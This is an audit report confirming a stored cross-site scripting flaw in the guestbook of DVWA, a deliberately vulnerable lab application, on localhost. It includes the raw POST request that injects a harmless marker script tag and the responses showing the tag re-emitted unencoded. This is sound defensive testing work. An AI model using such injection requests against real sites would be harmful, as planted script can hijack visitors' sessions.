# H8 Independent Audit — Stored XSS (guestbook)

**Hypothesis:** The guestbook at `vulnerabilities/xss_s/` stores name/message and later renders them without HTML encoding, enabling stored XSS that persists across requests.

**Class:** xss-stored  
**Location:** `vulnerabilities/xss_s/`  
**Auditor method:** independent live re-test (own payload; verifier evidence not consulted)  
**Target:** `http://localhost:4280` (DVWA, security=low)  
**Auth:** admin / password  

## Reproduction (auditor-designed)

1. Authenticated with session cookie; `security=low`.
2. Inspected `GET /vulnerabilities/xss_s/`: form fields `txtName`, `mtxMessage`, `btnSign`.
3. Crafted a unique marker payload (not taken from prior evidence):
   - **Name:** `audit8`
   - **Message:** `<script>/*AUD8_p7xQ2n4*/</script>`
4. Submitted via raw HTTP POST (client-side `maxlength` not relied upon):

```http
POST /vulnerabilities/xss_s/ HTTP/1.1
Host: localhost:4280
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=…; security=low

txtName=audit8&mtxMessage=%3Cscript%3E%2F%2AAUD8_p7xQ2n4%2A%2F%3C%2Fscript%3E&btnSign=Sign+Guestbook
```

5. Issued a **fresh** `GET /vulnerabilities/xss_s/` to test persistence across requests.

## Observations

**POST response (200):** guestbook already included the unencoded payload:

```html
<div id="guestbook_comments">Name: audit8<br />Message: <script>/*AUD8_p7xQ2n4*/</script><br /></div>
```

**Subsequent GET (200):** same raw HTML still present — storage is durable:

```html
<div id="guestbook_comments">Name: audit8<br />Message: <script>/*AUD8_p7xQ2n4*/</script><br /></div>
```

**Encoding checks:**
- Literal `<script>/*AUD8_p7xQ2n4*/</script>` appears in the response body (would be parsed as a script element by a browser).
- Entity-encoded form `&lt;script&gt;/*AUD8_p7xQ2n4*/…` is **absent**.

## Success criterion

Stored XSS is confirmed only if attacker-controlled HTML/JS is written server-side and re-emitted without encoding on a later request. That criterion was met: unique marker `AUD8_p7xQ2n4` inside a real `<script>` tag survived a new GET.

## Verdict

**audited-confirmed** — independently reproduced stored XSS on the guestbook.
